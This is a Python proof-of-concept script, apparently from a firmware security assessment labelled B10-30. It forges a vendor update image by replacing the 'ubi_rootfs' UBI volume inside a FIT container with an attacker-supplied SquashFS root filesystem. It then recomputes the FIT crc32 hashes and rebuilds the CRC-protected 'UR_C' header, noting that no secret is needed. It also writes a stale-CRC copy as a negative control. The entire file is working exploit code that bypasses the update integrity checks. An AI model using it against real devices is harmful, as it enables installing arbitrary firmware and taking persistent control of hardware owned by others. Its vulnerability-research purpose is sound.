#!/usr/bin/env python3
"""forge_image.py: put an attacker-modified rootfs into the vendor update container (B10-30 PoC).

  forge_image.py <vendor.bin> <new-rootfs.squashfs> <out.bin> [--stale-copy <out2.bin>]

--stale-copy additionally writes the forged image with the *original* CRC digits put back into the header
(the "attacker forgot the CRC" negative control).

Replaces the content of the UBI volume `ubi_rootfs` (252 x 126976-byte LEBs, dynamic volume) inside the FIT
`ubi` node by the new SquashFS image (padded to the same length), refreshes the FIT crc32 hash values and
rebuilds the 18-byte "UR_C" + board id + CRC-32/MPEG-2 header.  No secret is needed.
"""
import struct
import sys
import zlib
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))
import fit_tool as ft  # noqa: E402

vendor, sqfs, out = sys.argv[1:4]
stale = sys.argv[5] if len(sys.argv) == 6 and sys.argv[4] == '--stale-copy' else None
src = bytearray(Path(vendor).read_bytes())
new = Path(sqfs).read_bytes()
_, imgs, _, _ = ft.fit_images(bytes(src[ft.HDR_LEN:]))
ubi_node = [i for i in imgs if i['path'].split('/')[-1].startswith('ubi-')][0]
off, size = ubi_node['prop_off']['data'], len(ubi_node['props']['data'])
ubi = bytearray(src[ft.HDR_LEN + off:ft.HDR_LEN + off + size])
names, vols, meta, layout = ft.ubi_volumes(bytes(ubi))
vid = [k for k, v in names.items() if v == 'ubi_rootfs'][0]
vol = vols[vid]
leb = len(vol[0])
total = leb * len(vol)
assert len(new) <= total, 'squashfs (%d) does not fit into ubi_rootfs (%d bytes)' % (len(new), total)
pad = vol[len(vol) - 1][-1:]              # fill byte used behind the squashfs in the vendor volume
new_vol = new + pad * (total - len(new))
peb_of = {lnum: peb for peb, v, lnum in layout if v == vid}
for lnum in range(len(vol)):
    peb = peb_of[lnum]
    ubi[peb * 0x20000 + 4096: (peb + 1) * 0x20000] = new_vol[lnum * leb:(lnum + 1) * leb]
print('ubi_rootfs: volume id %d, %d LEBs x %d bytes; squashfs %d bytes + %d padding bytes (0x%02x)' % (
    vid, len(vol), leb, len(new), total - len(new), pad[0]))
tmp = Path(out).with_suffix('.ubi.tmp')
tmp.write_bytes(bytes(ubi))
ft.cmd_repack(vendor, str(tmp), out)
tmp.unlink()
if stale:
    d = bytearray(Path(out).read_bytes())
    d[10:18] = Path(vendor).read_bytes()[10:18]
    Path(stale).write_bytes(bytes(d))
    print('wrote %s (%d bytes) header=%r  <- forged payload, vendor CRC digits' % (stale, len(d), bytes(d[:18])))
